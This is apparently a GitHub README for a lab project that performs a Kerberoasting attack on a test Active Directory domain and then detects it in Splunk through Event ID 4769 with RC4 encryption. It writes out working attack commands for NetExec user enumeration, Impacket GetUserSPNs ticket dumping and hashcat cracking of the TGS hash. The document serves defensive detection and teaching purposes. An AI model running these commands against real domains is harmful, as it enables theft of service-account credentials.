# 🏰 Active Directory Attack & Detection — Kerberoasting with Splunk

> A **Red Team vs. Blue Team** home-lab project against a real Windows domain. I performed a full **Kerberoasting** attack from Kali against a Domain Controller, then detected the entire chain in **Splunk** using Kerberos event telemetry (Event ID 4769) forwarded from the DC.
>
> 🔗 **Project 3** of my SOC detection-engineering portfolio. [Project 1 — RDP Brute-Force](https://github.com/sanad-ctos/rdp-bruteforce-detection) caught the break-in; [Project 2 — Sysmon Post-Exploitation](https://github.com/sanad-ctos/sysmon-post-exploitation-detection) caught what happened after; **this one moves into the domain itself.**

![SIEM](https://img.shields.io/badge/SIEM-Splunk-orange)
![Target](https://img.shields.io/badge/Target-Active_Directory-0078D4)
![Attack](https://img.shields.io/badge/Attack-Kerberoasting-red)
![Detection](https://img.shields.io/badge/Detection-Event_ID_4769-green)
![Framework](https://img.shields.io/badge/Mapped_to-MITRE_ATT%26CK_T1558.003-informational)
![Environment](https://img.shields.io/badge/Environment-Isolated%20Lab-yellow)

---

## 📌 Table of Contents

1. [Summary](#-summary)
2. [Objective](#-objective)
3. [Lab Architecture](#-lab-architecture)
4. [Tools Used](#-tools-used)
5. [Key Concepts — Kerberos & Kerberoasting](#-key-concepts--kerberos--kerberoasting)
6. [Step 1 — Lab Setup (Vulnerable Service Account)](#-step-1--lab-setup-vulnerable-service-account)
7. [Step 2 — Enumeration](#-step-2--enumeration)
8. [Step 3 — Kerberoasting Attack](#-step-3--kerberoasting-attack)
9. [Step 4 — Cracking the Hash](#-step-4--cracking-the-hash)
10. [Step 5 — Forwarding DC Logs to Splunk](#-step-5--forwarding-dc-logs-to-splunk)
11. [Step 6 — Detection (SPL)](#-step-6--detection-spl)
12. [Results & Findings](#-results--findings)
13. [MITRE ATT&CK Mapping](#-mitre-attck-mapping)
14. [Lessons Learned & Improvements](#-lessons-learned--improvements)
15. [Disclaimer](#-disclaimer)

---

## 📝 Summary

Almost every enterprise runs on **Active Directory**, which makes it the single most valuable target for an attacker — and the single most important thing for a SOC to defend. This project demonstrates one of the most common real-world AD attacks, **Kerberoasting**, from both sides.

Acting as the **Red Team**, I used a low-privilege domain account to request a Kerberos service ticket for a service account (`svc-web`), extracted the ticket's encrypted hash, and cracked it **offline** to recover the account's password — all without triggering a single failed logon.

Acting as the **Blue Team**, I forwarded the **Domain Controller's** Security logs to **Splunk** and built a detection keyed on the tell-tale signature of Kerberoasting: a service-ticket request (**Event ID 4769**) using the weak **RC4 encryption type (0x17)**. Splunk caught the full attack — *who* attacked, *which* account they targeted, and *from where*.

---

## 🎯 Objective

To demonstrate **Active Directory attack detection** — the highest-value skill area for an enterprise SOC — end to end.

**SOC skills demonstrated:**

- **AD log source onboarding** — forwarding Domain Controller Security logs (Kerberos events) into a SIEM.
- **Attack-informed detection engineering** — understanding *how* Kerberoasting works in order to write a precise, low-false-positive detection.
- **Kerberos telemetry analysis** — reading Event ID 4769, ticket options, and encryption types.
- **Threat correlation** — tying an attacker source IP to a targeted service account.
- **MITRE ATT&CK fluency** — mapping the detection to T1558.003.

---

## 🏗️ Lab Architecture

An isolated lab on the `10.0.0.0/24` network with a real Windows domain, `domain.local`.

```
                     ISOLATED LAB — domain.local (10.0.0.0/24)
 ┌──────────────────────────────────────────────────────────────────────────┐
 │                                                                            │
 │   ┌────────────────────────┐    Kerberoasting (TGS request)  ┌──────────┐  │
 │   │   ATTACKER (Red Team)  │   ───────────────────────────▶  │  DOMAIN  │  │
 │   │   Kali Linux 2025.2    │        (Impacket, TCP 88)        │CONTROLLER│  │
 │   │   IP: 10.0.0.21        │                                  │ Win 2022 │  │
 │   └────────────────────────┘                                  │10.0.0.17 │  │
 │                                                               └────┬─────┘  │
 │                                      Security Event Logs (4769)     │        │
 │                                      via Universal Forwarder (9997) │        │
 │                                                                    ▼        │
 │                                                        ┌────────────────┐   │
 │                                                        │  SPLUNK SERVER │   │
 │                                                        │   10.0.0.1     │   │
 │                                                        │  Blue Team SIEM│   │
 │                                                        └────────────────┘   │
 └──────────────────────────────────────────────────────────────────────────┘
```

| Role | Host | IP | Notes |
|------|------|-----|-------|
| 🔴 Attacker | Kali Linux 2025.2 | `10.0.0.21` | Impacket, netexec, hashcat |
| 🏰 Domain Controller | Windows Server 2022 — `DC` | `10.0.0.17` | `domain.local`; forwards Security log |
| 🔵 SIEM | Splunk Enterprise | `10.0.0.1` | Receives DC logs; hosts detection |

---

## 🧰 Tools Used

| Tool | Side | Role |
|------|------|------|
| **Impacket (GetUserSPNs)** | 🔴 Red | Requests and extracts the Kerberoastable service ticket |
| **NetExec (nxc)** | 🔴 Red | Domain user enumeration over SMB |
| **hashcat** | 🔴 Red | Offline cracking of the TGS hash (mode 13100) |
| **Splunk Universal Forwarder** | 🔵 Blue | Ships DC Security logs to Splunk |
| **Splunk Enterprise** | 🔵 Blue | SIEM — SPL detection of Kerberoasting |
| **Windows Event Viewer / AD** | 🔵 Blue | Source of Kerberos Event ID 4769 |

---

## 🧠 Key Concepts — Kerberos & Kerberoasting

Kerberos is the authentication system of Active Directory. Think of it as a ticket office:

- A **TGT** is your "master passport" — you get it once at login; it proves who you are.
- A **TGS** is a "ticket for one service" — you request it (using your TGT) to talk to a specific service like a database or web app.
- An **SPN** (Service Principal Name) is the "name plate" that links a service to the account that runs it.

The critical detail: **a TGS is encrypted with the password of the account that runs the service.** So any authenticated user can request a service ticket, take it offline, and brute-force the encryption to recover the service account's password. That is **Kerberoasting** — and because service-account passwords are often old, weak, and never rotated, it works alarmingly often.

The attacker's giveaway: they request the ticket using the **weak RC4 encryption type (`0x17`)** because it's far easier to crack than modern AES. That RC4 request in the DC's logs is exactly what the Blue Team hunts for.

---

## 🛠️ Step 1 — Lab Setup (Vulnerable Service Account)

Because this is a freshly built lab domain, I seeded a realistic **Kerberoastable service account** to stand in for the kind of legacy service account every real company has. On the DC (PowerShell as Administrator):

```powershell
# A low-privilege domain user (the attacker's foothold — stands in for a phished/leaked credential)
New-ADUser -Name "redteam1" -SamAccountName "redteam1" -AccountPassword (ConvertTo-SecureString "Password123!" -AsPlainText -Force) -Enabled $true

# A service account with a weak password (the target)
New-ADUser -Name "svc-web" -SamAccountName "svc-web" -AccountPassword (ConvertTo-SecureString "Password1" -AsPlainText -Force) -Enabled $true -PasswordNeverExpires $true

# Register an SPN — THIS is what makes svc-web Kerberoastable
setspn -A HTTP/web.domain.local:8080 svc-web
```

Verifying the SPN registered correctly with `setspn -Q */*`:

![setspn query showing svc-web with its HTTP SPN registered](images/01_setspn_svcweb.png)

> In a real engagement `redteam1` represents a compromised low-privilege credential (e.g. from Project 1's brute-force or a phishing email), and `svc-web` represents a legacy service account you'd *discover* — not create.

---

## 🔍 Step 2 — Enumeration

Using the foothold credential, I enumerated the domain's user accounts over SMB with NetExec:

```bash
netexec smb 10.0.0.17 -u redteam1 -p 'Password123!' --users
```

This confirmed access (`[+]`) and listed the domain users — including the target service account `svc-web`.

![NetExec enumerating domain users including svc-web](images/02_netexec_enum.png)

---

## 🔴 Step 3 — Kerberoasting Attack

I requested the service ticket for every SPN-enabled account and dumped the crackable hash with Impacket's `GetUserSPNs`:

```bash
impacket-GetUserSPNs domain.local/redteam1:'Password123!' -dc-ip 10.0.0.17 -request -outputfile ticket.txt
```

It found `svc-web` (SPN `HTTP/web.domain.local:8080`) and produced its `$krb5tgs$23$` hash — the RC4-encrypted service ticket, ready for offline cracking.

![GetUserSPNs requesting the svc-web ticket and the resulting krb5tgs hash](images/03_getuserspns_hash.png)

---

## 💥 Step 4 — Cracking the Hash

I cracked the ticket offline with hashcat (mode **13100** = Kerberos 5, etype 23, TGS-REP) against `rockyou.txt`:

```bash
hashcat -m 13100 ticket.txt /usr/share/wordlists/rockyou.txt
```

**Result:** cracked in under a second — `svc-web` : **`Password1`**. The service account is now fully compromised.

![hashcat cracking the ticket and recovering the password Password1](images/04_hashcat_cracked.png)

---

## 📡 Step 5 — Forwarding DC Logs to Splunk

Kerberoasting is invisible to the *client* — the attack happens against the Domain Controller, so the evidence lives in the **DC's Security log**, not on any workstation. I installed the **Splunk Universal Forwarder on the Domain Controller** and forwarded the Security channel:

```ini
[WinEventLog://Security]
disabled = 0
index = main
renderXml = false
```

The forwarder ships to the Splunk indexer on TCP `9997`. The events that matter here:

| Event ID | Meaning | Relevance |
|----------|---------|-----------|
| **4769** | A Kerberos **service ticket (TGS)** was requested | The core Kerberoasting signal |
| 4768 | A Kerberos TGT was requested | AS-REP roasting / logons |
| 4771 | Kerberos pre-authentication failed | Password spraying |

---

## 🔵 Step 6 — Detection (SPL)

Kerberoasting requests service tickets with the weak **RC4 encryption type (`0x17`)** — a high-fidelity signal. This SPL surfaces exactly that:

```spl
index=main source="WinEventLog:Security" EventCode=4769 Ticket_Encryption_Type=0x17
| table _time, Account_Name, Service_Name, Client_Address, Ticket_Encryption_Type
```

**Splunk caught the full attack.** The detection shows *who* requested the ticket (`redteam1@DOMAIN.LOCAL`), *which* service was targeted (`svc-web`), *from where* (`10.0.0.21` — the Kali attacker), and the RC4 encryption type (`0x17`) that gives Kerberoasting away.

![Splunk detecting the Kerberoasting attack — Event 4769, svc-web, RC4 0x17, from 10.0.0.21](images/05_splunk_detection.png)

---

## 📈 Results & Findings

- ✅ **Attack succeeded:** recovered the `svc-web` service-account password (`Password1`) via Kerberoasting — offline, with **zero failed-logon noise**.
- ✅ **Detection succeeded:** Splunk surfaced the attack from the DC's Kerberos telemetry — **Event ID 4769** with **RC4 (0x17)** encryption, targeting `svc-web`, requested by `redteam1` from source `10.0.0.21`.
- ✅ **Full chain proven:** attacker action on Kali → Kerberos event on the Domain Controller → detection on Splunk.

**Analyst interpretation:** a single account requesting a service ticket with legacy RC4 encryption for a service account is a strong indicator of Kerberoasting. Correlated with the source IP, an analyst can immediately identify the compromised foothold account (`redteam1`) and the targeted service account (`svc-web`), then respond — rotate the service account's password (to a long, random one), and investigate the foothold.

---

## 🗺️ MITRE ATT&CK Mapping

| Tactic | Technique | ID | Detected by |
|--------|-----------|-----|-------------|
| Credential Access | **Kerberoasting** | **T1558.003** | Event 4769 + RC4 (0x17) |
| Discovery | Account Discovery | T1087.002 | Event 4769 volume / netexec enumeration |
| Credential Access | Password Spraying | T1110.003 | Events 4625 / 4771 (extendable) |

---

## 💡 Lessons Learned & Improvements

**What I learned:**
- How Kerberos authentication actually works (TGT, TGS, SPN) and *why* Kerberoasting is a legitimate protocol feature abused — not a software vulnerability.
- That the **Domain Controller**, not the endpoint, is the source of truth for AD attacks — so DC log forwarding is non-negotiable.
- Why the **RC4 (0x17)** encryption type is the highest-fidelity Kerberoasting indicator.
- A real troubleshooting lesson: a forwarder showing `Active forwards: None` with Winsock error 10061 meant the Splunk **receiving port (9997) wasn't enabled** — a reminder to verify the whole pipeline, not just the config file.

**What I'd improve:**
- **Alert on it** — save the detection as a real-time alert (Critical severity) so the SOC is notified live.
- **Reduce false positives** — baseline which accounts legitimately request RC4 tickets and alert on deviations.
- **Harden the target** — enforce long, random, managed service-account passwords (gMSA), and disable RC4 in favor of AES.
- **Expand coverage** — add AS-REP Roasting (4768, no pre-auth) and Password Spraying (4625/4771) detections, and layer in BloodHound-style attack-path awareness.

---

## ⚠️ Disclaimer

> This project was performed entirely within an **isolated, controlled home lab** that I own, on virtual machines with **no connection to production systems or the public internet**. All hosts, accounts, credentials, and the `domain.local` domain belong to the lab, and the vulnerable service account was created specifically to be detected.
>
> It is shared **strictly for educational and defensive (Blue Team) purposes** — understanding attacker techniques in order to detect them. **Do not** run these techniques against any system you do not own or lack explicit written authorization to test. Unauthorized access to computer systems is illegal.

---

<p align="center"><i>Project 3 of my SOC detection-engineering portfolio — break-in → post-exploitation → Active Directory.</i></p>
